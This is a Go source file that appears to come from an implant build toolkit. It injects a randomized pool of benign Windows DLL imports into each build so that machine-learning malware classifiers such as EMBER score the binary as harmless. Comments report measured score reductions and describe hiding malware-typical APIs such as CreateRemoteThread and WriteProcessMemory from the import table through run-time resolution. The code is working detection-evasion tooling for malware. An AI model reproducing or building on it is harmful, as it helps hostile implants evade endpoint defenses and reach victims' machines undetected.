package buildtag

// IAT CAMOUFLAGE — adding benign imports, because the import table is what a
// static classifier reads most sharply.
//
// WHY THIS EXISTS. Measured in docs/E2E_TESTLOG.md Test 106, a Go-built
// artefact scores ~0.94 on EMBER2024 where real third-party software sits at
// 0.004, and an unmodified Go hello-world scores 0.993. Test 107 then showed
// that every content-level lever this tree already had makes that WORSE, garble
// by +0.76. The reason for the baseline was logged as unexplained.
//
// It has a published explanation. Fabian Mosch's "Evading Machine Learning
// Based Detections" (https://msecops.de/blog/posts/ml-evasion/, companion to
// his x33fcon talk "The Art of Evasion") describes exactly this effect for Nim:
// an ML engine learns a LANGUAGE's uniform import table, so eventually even a
// hello-world in that language is flagged — "because every Nim binary contains
// the exact same benign-looking imports in its IAT". Measured here, that is
// precisely our shape: a Go windows/amd64 PE imports 48 functions and all 48
// are from kernel32.dll, in every single build.
//
// The same work, building on Brandon Mez0's
// https://mez0.cc/posts/evaluating-implants-with-ember/, reports that adding
// benign IAT entries is the single largest downward lever on an EMBER score —
// 141 added imports for a 93% reduction on a small C loader — while adding
// malware-typical imports moves it the other way. Three smaller levers are also
// named there: a valid code-signing certificate, export-table entries, and a
// larger .pdata section (more functions).
//
// WHAT IS ADAPTED AND WHAT IS NOT. The idea is adapted; no code is, and the
// mechanism had to be found for Go rather than translated. RustPack is
// commercial and closed, the blog shows no source, and its technique is a Rust
// one. For a pure-Go binary (CGO_ENABLED=0, internal linking) the way to get a
// real IAT entry is the directive the runtime uses for its own kernel32
// imports:
//
//	//go:cgo_import_dynamic localName RealName "some.dll"
//	//go:linkname localName localName
//	var localName uintptr
//
// plus a package-level reference so dead-code elimination keeps it. Verified:
// adding four such directives to a test binary produced shlwapi.dll(1),
// advapi32.dll(1) and user32.dll(2) in the import table, and the binary still
// ran on Windows.
//
// THE POOL IS CURATED AGAINST A STATED RULE, not scraped. Two constraints the
// blog is explicit about:
//
//   - MALWARE-TYPICAL IMPORTS RAISE THE SCORE. So the injection, credential and
//     process-manipulation cluster is deliberately absent: no OpenProcess,
//     VirtualAllocEx, WriteProcessMemory, CreateRemoteThread, EnumProcesses,
//     ReadProcessMemory, CryptUnprotectData, LsaOpenPolicy, SetWindowsHookEx,
//     GetAsyncKeyState. Adding those would be an own goal.
//
//     MEASURED ON THIS TREE, not taken on authority. This repository resolves 54
//     APIs at run time through syscall.NewLazyDLL, so they never reach the
//     import table — including CreateRemoteThread, OpenProcess, VirtualAllocEx,
//     WriteProcessMemory and ImpersonateLoggedOnUser. Declaring exactly those 40
//     statically instead, on the same artefact:
//
//	                                   EMBER             engine
//	baseline (48 imports)              0.0836            0.1198
//	+40 of our OWN APIs                0.1314  (+0.048)  0.2312  (+0.111)
//	+120 from this pool                0.0387  (-0.045)  0.0180  (-0.102)
//	both together                      0.0562  (-0.027)  0.1174  (-0.003)
//
//     So it is not "imports" that move the score, it is WHICH imports — and
//     mixing the two cancels most of the benefit. That makes the exclusion rule
//     worth about 0.10 on the engine rather than a matter of taste, and it also
//     vindicates the tree's existing use of NewLazyDLL for that cluster: hiding
//     the malware-typical half is right, hiding the benign half is what costs.
//   - THE CAMOUFLAGE MUST NOT BECOME ITS OWN IoC. A fixed list in every build
//     is a signature. So a random subset of a random size is drawn per build,
//     the local symbol names are random hex, and the references are spread over
//     several generated files with random names rather than collected in one
//     obvious table.
//
// What the pool is: the import profile of an ordinary desktop/installer
// application — window metrics, GDI objects, COM/BSTR plumbing, shell path
// helpers, version resources, multimedia timers, common dialogs, registry
// reads. Every symbol is a long-standing ANSI or suffix-free export of an
// in-box DLL, because a name that does not resolve at load time makes the image
// UNSTARTABLE rather than merely conspicuous.
//
// THAT RISK IS NOT COVERED BY THE GO TESTS, and they cannot cover it: they run
// on the build host and only check that every emitted name came from the pool.
// Whether each pool name RESOLVES is a property of Windows, so it is verified by
// execution on a real host and recorded in docs/E2E_TESTLOG.md (Test 110):
// eight artefacts built through the shipped controller->kitgen path, one of them
// importing the ENTIRE pool, all of which load, start, and reach a running
// libp2p node with a real peer ID.
//
// ANY EDIT TO THE POOL INVALIDATES THAT. A new name is an untested name, and an
// untested name is a potentially unstartable implant — which is not a trade this
// feature is allowed to make. Re-run the full-pool build and start it.
//
// HONEST SCOPE. This changes what the import table LOOKS like. The functions
// are never called — the addresses are only referenced so the linker keeps
// them — so an analyst who asks "is any of this used" gets a clear answer, and
// a dynamic/behavioural detection sees nothing new. It is a static-feature
// measure, in the same family as pkg/mutate's conformity goal and with the same
// caveat: a score is not a detection.

import (
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strings"
)

// benignImports is the pool, grouped by the DLL that exports them. Grouped
// because the DLL set is itself a feature: drawing 40 names from one library
// would read as odd, so the generator spreads its draw over the groups.
var benignImports = map[string][]string{
	// Window and input metrics. The profile of anything with a UI.
	"user32.dll": {
		"GetSystemMetrics", "CharUpperA", "CharLowerA", "MessageBeep",
		"GetDesktopWindow", "GetDC", "ReleaseDC", "GetCursorPos",
		"IsWindowVisible", "SetRect", "CopyRect", "PtInRect", "IsRectEmpty",
		"GetSysColor", "MapVirtualKeyA", "GetDoubleClickTime",
		"GetCaretBlinkTime", "LoadCursorA", "GetForegroundWindow",
		"GetShellWindow", "GetMessageTime", "GetInputState",
		"GetActiveWindow", "GetFocus", "GetCapture", "GetParent",
		"GetWindowRect", "GetClientRect", "ClientToScreen", "ScreenToClient",
		"WindowFromPoint", "GetTopWindow", "ShowCursor", "IsZoomed",
		"IsIconic", "GetKeyboardType", "GetSystemMenu",
	},
	// Drawing. Present in every application that paints anything.
	"gdi32.dll": {
		"GetStockObject", "CreateSolidBrush", "DeleteObject", "GetDeviceCaps",
		"SetTextColor", "SetBkColor", "GetTextMetricsA", "CreateCompatibleDC",
		"DeleteDC", "SelectObject", "SetMapMode", "GetMapMode", "Rectangle",
		"MoveToEx", "LineTo", "SetPixel", "GetPixel", "CreatePen",
		"GetTextExtentPoint32A", "SaveDC", "RestoreDC", "GetBkColor",
	},
	// COM plumbing. Hard to find a Windows application without it.
	"ole32.dll": {
		"CoInitialize", "CoUninitialize", "CoCreateGuid", "CoTaskMemFree",
		"CoTaskMemAlloc", "StringFromGUID2", "CLSIDFromString",
		"OleInitialize", "OleUninitialize", "CoGetMalloc", "CoFreeUnusedLibraries",
	},
	// BSTR/VARIANT handling — the automation side of the same story.
	"oleaut32.dll": {
		"SysAllocString", "SysFreeString", "SysStringLen", "VariantInit",
		"VariantClear", "VariantCopy", "VariantChangeType", "SafeArrayCreate",
		"SafeArrayDestroy", "SafeArrayGetDim", "SysAllocStringLen",
	},
	// Path helpers. Installer and document-handling code is full of these.
	"shlwapi.dll": {
		"PathFileExistsA", "PathFindExtensionA", "PathFindFileNameA",
		"PathIsDirectoryA", "PathAppendA", "PathCombineA",
		"PathRemoveFileSpecA", "PathStripPathA", "StrCmpNIA", "StrStrIA",
		"StrTrimA", "PathIsRelativeA", "PathCanonicalizeA",
		"PathAddBackslashA", "PathQuoteSpacesA", "PathUnquoteSpacesA",
		"PathRemoveBackslashA", "PathStripToRootA", "PathIsUNCA",
	},
	// Known-folder lookups: the signature of a well-behaved installed app.
	"shell32.dll": {
		"SHGetFolderPathA", "SHGetSpecialFolderPathA", "SHGetFileInfoA",
		"SHGetDesktopFolder", "ExtractIconA", "DragQueryFileA",
		"SHGetPathFromIDListA", "SHCreateDirectoryExA",
	},
	// Reading one's own version resource. Pairs with a version-info block.
	"version.dll": {
		"GetFileVersionInfoSizeA", "GetFileVersionInfoA", "VerQueryValueA",
	},
	// Multimedia timers — ordinary in desktop software, rare in loaders.
	"winmm.dll": {
		"timeGetTime", "timeBeginPeriod", "timeEndPeriod", "waveOutGetNumDevs",
		"timeGetDevCaps", "mciGetErrorStringA",
	},
	// Common dialogs. Nothing headless ever has these.
	"comdlg32.dll": {
		"GetOpenFileNameA", "GetSaveFileNameA", "ChooseColorA", "ChooseFontA",
		"FindTextA", "CommDlgExtendedError",
	},
	// Registry READS and the plainest identity call. Deliberately no LSA, no
	// token manipulation, no service control: those are the malware-typical
	// half of advapi32.
	"advapi32.dll": {
		"RegCloseKey", "RegOpenKeyExA", "RegQueryValueExA", "RegEnumKeyExA",
		"RegQueryInfoKeyA", "RegEnumValueA", "GetUserNameA", "IsTextUnicode",
		"RegFlushKey", "RegGetValueA",
	},
}

// poolSize is the number of distinct names available, computed rather than
// written down so the two cannot drift apart.
func poolSize() int {
	n := 0
	for _, v := range benignImports {
		n += len(v)
	}
	return n
}

// JunkOptions sizes the junk-code pass. The zero value reproduces the
// behaviour this package had before import camouflage existed, so an existing
// caller keeps its semantics without saying anything.
type JunkOptions struct {
	// Functions is the number of control-flow junk functions to emit. 0 means
	// the historical 3–6. Raising it grows .pdata, which the published analysis
	// lists as a (small) downward lever on an EMBER score: a loader with one
	// main function has almost no function-table entries, ordinary software has
	// many.
	Functions int
	// Imports is how many benign IAT entries to add. 0 means none — the
	// historical behaviour. Negative means "a random size", which is what a
	// per-build draw wants; use RandomImports.
	Imports int
}

// RandomImports asks for a random number of imports per build rather than a
// fixed one, because a constant count is itself a weak signature.
const RandomImports = -1

// InjectJunkCodeWith is InjectJunkCode with the sizing exposed. See
// JunkOptions, and the file comment for what import camouflage is and is not.
func InjectJunkCodeWith(workDir, goos string, o JunkOptions) error {
	if err := injectJunkFuncs(workDir, goos, o.Functions); err != nil {
		return err
	}
	if o.Imports == 0 {
		return nil
	}
	// Windows only: the directive produces a PE import table entry. On other
	// platforms there is no equivalent to add, so it is skipped rather than
	// emulated — a Linux build with a fabricated DT_NEEDED would be a
	// different technique with different costs, and inventing one here would be
	// claiming a measurement that was never taken.
	if goos != "windows" {
		return nil
	}
	n := o.Imports
	if n < 0 {
		// THE BAND IS MEASURED, not guessed. Sweeping 0/40/80/120/133 added
		// imports on a rascal build (docs/E2E_TESTLOG.md Test 108):
		//
		//	+IAT    EMBER             engine
		//	   0    0.0837            0.0948
		//	  40    0.0526  (-0.031)  0.0287  (-0.066)
		//	  80    0.0588  (-0.025)  0.0177  (-0.077)
		//	 120    0.0295  (-0.054)  0.0184  (-0.076)
		//	 133    0.0383  (-0.045)  0.0247  (-0.070)
		//
		// So it is a PLATEAU with an optimum near 120, not the monotonic "more
		// is better" the published write-up reports for a small C loader — at
		// the pool maximum both models get worse again. The band therefore sits
		// on the plateau rather than at the top, and stays a band because a
		// build whose import count is exactly 120 every time has traded a
		// variable signature for a constant one.
		const lo = 96
		max := poolSize()
		if max <= lo {
			n = max
		} else {
			n = lo + CryptoRandIntn(max-lo+1)
		}
	}
	if max := poolSize(); n > max {
		n = max
	}
	return injectImportCamouflage(workDir, n)
}

// pick draws n distinct (dll, api) pairs, spreading the draw across DLLs so one
// library does not dominate — the DLL set is itself a feature.
func pick(n int) map[string][]string {
	dlls := make([]string, 0, len(benignImports))
	for k := range benignImports {
		dlls = append(dlls, k)
	}
	sort.Strings(dlls) // deterministic iteration; the RANDOMNESS comes from below

	// Shuffle the DLL order and each DLL's own list, then deal round-robin.
	for i := len(dlls) - 1; i > 0; i-- {
		j := CryptoRandIntn(i + 1)
		dlls[i], dlls[j] = dlls[j], dlls[i]
	}
	avail := make(map[string][]string, len(dlls))
	for _, d := range dlls {
		src := append([]string(nil), benignImports[d]...)
		for i := len(src) - 1; i > 0; i-- {
			j := CryptoRandIntn(i + 1)
			src[i], src[j] = src[j], src[i]
		}
		avail[d] = src
	}

	out := make(map[string][]string)
	for taken := 0; taken < n; {
		progress := false
		for _, d := range dlls {
			if taken >= n {
				break
			}
			if len(avail[d]) == 0 {
				continue
			}
			out[d] = append(out[d], avail[d][0])
			avail[d] = avail[d][1:]
			taken++
			progress = true
		}
		if !progress {
			break // pool exhausted
		}
	}
	return out
}

// injectImportCamouflage writes 2–4 generated files, each carrying part of the
// draw. Several files with random names rather than one: the blog's own warning
// is that a camouflage implementation which looks the same every time becomes
// the indicator it was meant to avoid.
func injectImportCamouflage(workDir string, n int) error {
	dir := filepath.Join(workDir, "pkg", "buildtag")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return err
	}
	chosen := pick(n)

	// Flatten to a stable order, then split into chunks.
	type entry struct{ dll, api, local string }
	var all []entry
	dlls := make([]string, 0, len(chosen))
	for d := range chosen {
		dlls = append(dlls, d)
	}
	sort.Strings(dlls)
	for _, d := range dlls {
		for _, api := range chosen[d] {
			h, err := RandomHex(7)
			if err != nil {
				return err
			}
			all = append(all, entry{d, api, "_i" + h})
		}
	}
	if len(all) == 0 {
		return nil
	}

	files := 2 + CryptoRandIntn(3) // 2-4
	if files > len(all) {
		files = len(all)
	}
	per := (len(all) + files - 1) / files

	for f := 0; f < files; f++ {
		lo := f * per
		if lo >= len(all) {
			break
		}
		hi := lo + per
		if hi > len(all) {
			hi = len(all)
		}
		part := all[lo:hi]

		tag, err := RandomHex(5)
		if err != nil {
			return err
		}
		var sb strings.Builder
		sb.WriteString("package buildtag\n\n")
		sb.WriteString("// Generated per build. Benign import-table entries: the addresses are\n")
		sb.WriteString("// referenced so the linker keeps them, and nothing here is ever called.\n")
		sb.WriteString("// See pkg/buildtag/junkimports.go for why, and for what it does not claim.\n\n")
		sb.WriteString("import _ \"unsafe\"\n\n")
		for _, e := range part {
			fmt.Fprintf(&sb, "//go:cgo_import_dynamic %s %s %q\n", e.local, e.api, e.dll)
			fmt.Fprintf(&sb, "//go:linkname %s %s\n", e.local, e.local)
			fmt.Fprintf(&sb, "var %s uintptr\n\n", e.local)
		}
		// The retention reference. A package-level slice initializer is a real
		// use, so dead-code elimination keeps every symbol in it.
		fmt.Fprintf(&sb, "var _r%s = [...]uintptr{\n", tag)
		for _, e := range part {
			fmt.Fprintf(&sb, "\t%s,\n", e.local)
		}
		sb.WriteString("}\n")

		name := fmt.Sprintf("zz_%s_windows.go", tag)
		if err := os.WriteFile(filepath.Join(dir, name), []byte(sb.String()), 0o644); err != nil {
			return err
		}
	}
	return nil
}
